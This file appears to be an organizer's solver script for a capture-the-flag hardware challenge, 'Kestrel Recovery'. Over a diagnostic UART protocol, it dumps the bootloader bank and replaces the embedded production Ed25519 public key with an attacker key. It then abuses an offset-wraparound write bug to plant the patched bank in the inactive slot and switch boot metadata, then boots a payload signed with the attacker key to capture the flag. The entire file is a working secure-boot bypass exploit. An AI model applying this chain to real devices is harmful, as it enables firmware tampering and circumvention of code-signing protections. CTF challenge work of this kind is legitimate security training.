#!/usr/bin/env python3
"""Organizer solver for Kestrel Recovery (Challenge-2).

Faithful to the participant surface: only the shipped maintenance payload and
what can be extracted from the live diagnostic UART (KD/1 frames).

Path:
1. Dump the active recovery bank via KD READ.
2. Recover the production Ed25519 pubkey from the dump (last 32 bytes of the
   used bank image — ``.rodata.embedded_pubkey``).
3. Patch that pubkey to an ephemeral player key; fix bank CRC.
4. Flight-relative offset wraparound → inactive Bank B + meta flip.
5. Sign ``images/recorder-reader.bin`` with the player key; honest flight write.
6. Reboot and capture ``FLAG=...``.

Requires: pwntools, cryptography.
"""

from __future__ import annotations

import argparse
import re
import struct
import sys
import zlib
from pathlib import Path

from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey
from cryptography.hazmat.primitives import serialization
from pwn import context, log, remote, success

context.log_level = "info"

ROOT = Path(__file__).resolve().parents[1]

K3FL = 0x4C46334B
K3MD = 0x444D334B
K3BL = 0x4C42334B

KD_SYNC = b"KD"
KD_VERSION = 0x01
KD_CMD_STATUS = 0x01
KD_CMD_READ = 0x02
KD_CMD_WRITE_OPEN = 0x10
KD_CMD_WRITE_DATA = 0x11
KD_CMD_WRITE_COMMIT = 0x12
KD_CMD_REBOOT = 0x20

FLIGHT_BASE = 0x000B0000
FLIGHT_HEADER_SIZE = 80
FLIGHT_SIZE = 0x00080000
FLIGHT_ENTRY = FLIGHT_BASE + FLIGHT_HEADER_SIZE
BANK_A_BASE = 0x00010000
BANK_B_BASE = 0x00050000
BANK_SIZE = 0x00040000
META_BASE = 0x00004000
META_SIZE = 32
BL_HEADER_SIZE = 32
CHUNK = 256

DEFAULT_FLIGHT_PAYLOAD = (
    ROOT / "distribution" / "participant" / "images" / "recorder-reader.bin"
)

HEX_FIELD_RE = re.compile(r"\bHEX=([0-9A-Fa-f]+)\b")
BANK_FIELD_RE = re.compile(r"\bBL=([AB])\b")
BASE_FIELD_RE = re.compile(r"\bBL_BASE=([0-9A-Fa-f]+)\b")


def crc32_ieee(data: bytes) -> int:
    return zlib.crc32(data) & 0xFFFFFFFF


def crc16_ccitt_false(data: bytes) -> int:
    crc = 0xFFFF
    for byte in data:
        crc ^= byte << 8
        for _ in range(8):
            if crc & 0x8000:
                crc = ((crc << 1) ^ 0x1021) & 0xFFFF
            else:
                crc = (crc << 1) & 0xFFFF
    return crc


def u32(data: bytes) -> int:
    return struct.unpack("<I", data)[0]


def flight_wrap_offset(abs_nor: int) -> int:
    return (abs_nor - FLIGHT_BASE) & 0xFFFFFFFF


def kd_frame(cmd: int, body: bytes = b"") -> bytes:
    if len(body) > 256:
        raise RuntimeError("KD body too large")
    head = struct.pack("<BBH", KD_VERSION, cmd & 0xFF, len(body))
    covered = head + body
    return KD_SYNC + covered + struct.pack(">H", crc16_ccitt_false(covered))


def recv_diag_line(io, *, timeout: float = 5.0) -> str:
    line = io.recvline(timeout=timeout)
    text = line.decode("ascii", errors="replace").strip()
    if not text.startswith("K3DIAG/1"):
        # Skip boot noise if any; keep reading until a diag line.
        for _ in range(64):
            if text.startswith("K3DIAG/1"):
                break
            line = io.recvline(timeout=timeout)
            text = line.decode("ascii", errors="replace").strip()
    if not text.startswith("K3DIAG/1"):
        raise RuntimeError(f"expected K3DIAG/1 line, got {text!r}")
    return text


def kd_transact(io, cmd: int, body: bytes = b"") -> str:
    io.send(kd_frame(cmd, body))
    return recv_diag_line(io)


def expect_ok(response: str, *needles: str) -> None:
    for needle in needles:
        if needle not in response:
            raise RuntimeError(f"missing {needle!r} in {response!r}")


def eeprom_header(*, offset: int, length: int) -> bytes:
    return struct.pack("<II", offset & 0xFFFFFFFF, length & 0xFFFFFFFF)


def eeprom_write(io, blob: bytes, *, offset: int) -> None:
    hdr = eeprom_header(offset=offset, length=len(blob))
    expect_ok(
        kd_transact(io, KD_CMD_WRITE_OPEN, hdr),
        "CHECK=EEPROM",
        "DATA=OPEN",
    )
    for i in range(0, len(blob), CHUNK):
        chunk = blob[i : i + CHUNK]
        expect_ok(
            kd_transact(io, KD_CMD_WRITE_DATA, chunk),
            "CHECK=EEPROM",
            "DATA=WRITE",
        )
        if (i // CHUNK) % 64 == 0:
            log.info("  wrote %d/%d bytes", min(i + CHUNK, len(blob)), len(blob))
    expect_ok(
        kd_transact(io, KD_CMD_WRITE_COMMIT),
        "CHECK=EEPROM",
        "DATA=COMMIT",
    )


def eeprom_write_flight(io, blob: bytes) -> None:
    eeprom_write(io, blob, offset=0)


def eeprom_write_abs(io, abs_base: int, blob: bytes) -> None:
    eeprom_write(io, blob, offset=flight_wrap_offset(abs_base))


def eeprom_read(io, offset: int, length: int) -> bytes:
    if length < 1 or length > CHUNK:
        raise RuntimeError(f"read length must be 1..{CHUNK}")
    # Wire len is u8; 0 means 256.
    wire_len = 0 if length == CHUNK else length
    body = struct.pack("<I", offset & 0xFFFFFFFF) + bytes([wire_len])
    response = kd_transact(io, KD_CMD_READ, body)
    expect_ok(response, "CHECK=EEPROM", "DATA=READ")
    match = HEX_FIELD_RE.search(response)
    if match is None:
        raise RuntimeError(f"no HEX field in {response!r}")
    raw = bytes.fromhex(match.group(1))
    if len(raw) != length:
        raise RuntimeError(f"HEX length {len(raw)} != {length}")
    return raw


def active_bank_base(io) -> int:
    response = kd_transact(io, KD_CMD_STATUS)
    base_match = BASE_FIELD_RE.search(response)
    if base_match is not None:
        return int(base_match.group(1), 16)
    match = BANK_FIELD_RE.search(response)
    if match is None:
        raise RuntimeError(f"no BL/BL_BASE field in {response!r}")
    letter = match.group(1)
    if letter == "A":
        return BANK_A_BASE
    if letter == "B":
        return BANK_B_BASE
    raise RuntimeError(f"unexpected BL={letter!r}")


def dump_bank_image(io, base: int) -> bytes:
    hdr = eeprom_read(io, base, BL_HEADER_SIZE)
    if u32(hdr[0:4]) != K3BL:
        raise RuntimeError(f"bad bank magic at {base:#x}: {hdr[:4].hex()}")
    length = u32(hdr[4:8])
    if length < BL_HEADER_SIZE or length > BANK_SIZE:
        raise RuntimeError(f"bad bank length {length:#x}")

    out = bytearray(hdr)
    log.info("dumping bank image @%#x (%d bytes)", base, length)
    for off in range(BL_HEADER_SIZE, length, CHUNK):
        n = min(CHUNK, length - off)
        out.extend(eeprom_read(io, base + off, n))
        if ((off - BL_HEADER_SIZE) // CHUNK) % 32 == 0:
            log.info("  dumped %d/%d bytes", len(out), length)
    if len(out) != length:
        raise RuntimeError(f"bank dump size {len(out)} != {length}")
    return bytes(out)


def extract_production_pubkey(bank: bytes) -> tuple[int, bytes]:
    length = u32(bank[4:8])
    if length != len(bank):
        raise RuntimeError(f"bank buffer length {len(bank)} != header length {length}")
    if length < BL_HEADER_SIZE + 32:
        raise RuntimeError("bank image too small for embedded pubkey")
    idx = length - 32
    pk = bank[idx : idx + 32]
    if pk == bytes(32) or pk == bytes([0xFF] * 32):
        raise RuntimeError("embedded pubkey looks empty")
    if bank.count(pk) != 1:
        raise RuntimeError("ambiguous production pubkey candidate in bank dump")
    return idx, pk


def fix_bank_crc(bank: bytearray) -> None:
    length = u32(bytes(bank[4:8]))
    if length < BL_HEADER_SIZE or length > len(bank):
        raise RuntimeError(f"bad bank length {length:#x}")
    hdr = bytearray(bank[:BL_HEADER_SIZE])
    struct.pack_into("<I", hdr, 20, 0)
    crc = crc32_ieee(bytes(hdr) + bytes(bank[BL_HEADER_SIZE:length]))
    struct.pack_into("<I", bank, 20, crc)


def patch_bank_pubkey(bank: bytes, old_pk: bytes, new_pk: bytes, idx: int) -> bytes:
    if len(old_pk) != 32 or len(new_pk) != 32:
        raise RuntimeError("pubkeys must be 32 bytes")
    if bank[idx : idx + 32] != old_pk:
        raise RuntimeError("pubkey offset mismatch")
    out = bytearray(bank)
    out[idx : idx + 32] = new_pk
    fix_bank_crc(out)
    log.info(
        "patched pubkey at bank offset %#x; crc=%08X",
        idx,
        u32(bytes(out[20:24])),
    )
    return bytes(out)


def meta_select_b(generation_a: int = 1, generation_b: int = 2) -> bytes:
    block = struct.pack("<IIIIIIII", K3MD, 1, generation_a, generation_b, 0, 1, 0, 0)
    assert len(block) == META_SIZE
    return block


def build_signed_flight(payload: bytes, private: Ed25519PrivateKey) -> bytes:
    if not payload:
        raise RuntimeError("empty flight payload")
    if len(payload) > (FLIGHT_SIZE - FLIGHT_HEADER_SIZE):
        raise RuntimeError("flight payload too large")
    signature = private.sign(payload)
    hdr = (
        struct.pack(
            "<IIII",
            K3FL,
            FLIGHT_HEADER_SIZE,
            len(payload),
            FLIGHT_ENTRY,
        )
        + signature
    )
    assert len(hdr) == FLIGHT_HEADER_SIZE
    return hdr + payload


def load_or_make_player_key(path: Path | None) -> tuple[Ed25519PrivateKey, bytes]:
    if path is not None and path.is_file():
        data = path.read_bytes()
        if data.startswith(b"-----"):
            private = serialization.load_pem_private_key(data, password=None)
        elif len(data) == 32:
            private = Ed25519PrivateKey.from_private_bytes(data)
        else:
            raise RuntimeError(f"unsupported player key: {path}")
    else:
        private = Ed25519PrivateKey.generate()
        log.info("generated ephemeral player Ed25519 key")
    assert isinstance(private, Ed25519PrivateKey)
    public = private.public_key().public_bytes(
        encoding=serialization.Encoding.Raw,
        format=serialization.PublicFormat.Raw,
    )
    return private, public


def resolve_flight_payload(path: Path) -> Path:
    build_payload = ROOT / "build" / "firmware" / "flight_test.bin"
    if path == DEFAULT_FLIGHT_PAYLOAD and build_payload.is_file():
        blob = build_payload.read_bytes()
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_bytes(blob)
        log.info("staged participant payload at %s (%d bytes)", path, len(blob))
        return path
    if path.is_file():
        return path
    raise RuntimeError(
        f"missing flight payload {path} (shipped as images/recorder-reader.bin)"
    )


def solve_uart(
    host: str,
    port: int,
    *,
    flight_payload_path: Path,
    player_sk_path: Path | None,
    dump_path: Path | None,
) -> str:
    flight_payload = resolve_flight_payload(flight_payload_path).read_bytes()
    private, player_pk = load_or_make_player_key(player_sk_path)

    io = remote(host, port)
    try:
        boot = io.recvuntil(b"K3DIAG/1 READY", timeout=30)
        boot_text = boot.decode("ascii", errors="replace")
        if "K3DIAG/1 READY" not in boot_text:
            raise RuntimeError("did not reach diagnostic READY")
        # Drain trailing newline after READY.
        try:
            io.recvline(timeout=0.5)
        except Exception:
            pass
        log.info("diagnostic ready")

        base = active_bank_base(io)
        bank = dump_bank_image(io, base)
        if dump_path is not None:
            dump_path.write_bytes(bank)
            log.info("wrote bank dump to %s", dump_path)

        pk_off, production_pk = extract_production_pubkey(bank)
        log.info("production pubkey @%#x: %s", pk_off, production_pk.hex())
        patched_bank = patch_bank_pubkey(bank, production_pk, player_pk, pk_off)
        meta = meta_select_b()
        flight_image = build_signed_flight(flight_payload, private)

        wrap_b = flight_wrap_offset(BANK_B_BASE)
        wrap_meta = flight_wrap_offset(META_BASE)
        log.info(
            "writing patched bank B (%d bytes) via wrap offset %#x",
            len(patched_bank),
            wrap_b,
        )
        eeprom_write_abs(io, BANK_B_BASE, patched_bank)

        log.info("writing meta active_bank=B via wrap offset %#x", wrap_meta)
        eeprom_write_abs(io, META_BASE, meta)

        log.info("writing signed flight image (%d bytes)", len(flight_image))
        eeprom_write_flight(io, flight_image)

        log.info("pre-reboot status: %s", kd_transact(io, KD_CMD_STATUS))
        magic = eeprom_read(io, BANK_B_BASE, 4)
        log.info("bank B magic: %s", magic.hex())

        log.info("rebooting")
        io.send(kd_frame(KD_CMD_REBOOT))
        # REBOOT ack then Mask-ROM…FLAG
        try:
            recv_diag_line(io, timeout=2.0)
        except Exception:
            pass

        io.timeout = 1.0
        buf = b""
        try:
            buf = io.recvuntil(b"FLAG=", timeout=30)
            buf += io.recvuntil(b"\n", timeout=5)
            try:
                buf += io.recvuntil(b"K3DIAG/1 READY", timeout=10)
                buf += io.recvline(timeout=1)
            except Exception:
                pass
        except Exception as err:
            extra = b""
            try:
                extra = io.recv(timeout=2)
            except Exception:
                pass
            text = (buf + extra).decode("ascii", errors="replace")
            log.info("reboot uart:\n%s", text)
            raise RuntimeError(f"FLAG not found after reboot ({err})") from err

        text = buf.decode("ascii", errors="replace")
        log.info("reboot uart:\n%s", text)
        for line in text.splitlines():
            if "FLAG=" in line:
                flag = line.split("FLAG=", 1)[1].strip()
                if flag:
                    if "K3DIAG/1 READY" not in text:
                        log.warning(
                            "flight did not hand off to diagnostic; console may hang"
                        )
                    return flag
        raise RuntimeError("FLAG not found after reboot")
    finally:
        io.close()


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(
        description="Kestrel Recovery solver — participant kit + live UART only"
    )
    parser.add_argument("--host", default="127.0.0.1", help="UART host")
    parser.add_argument("--port", type=int, default=43211, help="UART port")
    parser.add_argument(
        "--flight-payload",
        type=Path,
        default=DEFAULT_FLIGHT_PAYLOAD,
        help="maintenance payload (default: distribution/.../recorder-reader.bin)",
    )
    parser.add_argument(
        "--dump-bank",
        type=Path,
        help="optional path to save the remote bank dump",
    )
    parser.add_argument(
        "--player-sk",
        type=Path,
        help="optional player Ed25519 PEM/raw seed (default: ephemeral)",
    )
    args = parser.parse_args(argv)

    flag = solve_uart(
        args.host,
        args.port,
        flight_payload_path=args.flight_payload,
        player_sk_path=args.player_sk,
        dump_path=args.dump_bank,
    )
    success("flag = %s", flag)
    return 0


if __name__ == "__main__":
    try:
        raise SystemExit(main())
    except Exception as err:
        print(f"solve: {err}", file=sys.stderr)
        raise SystemExit(1) from err
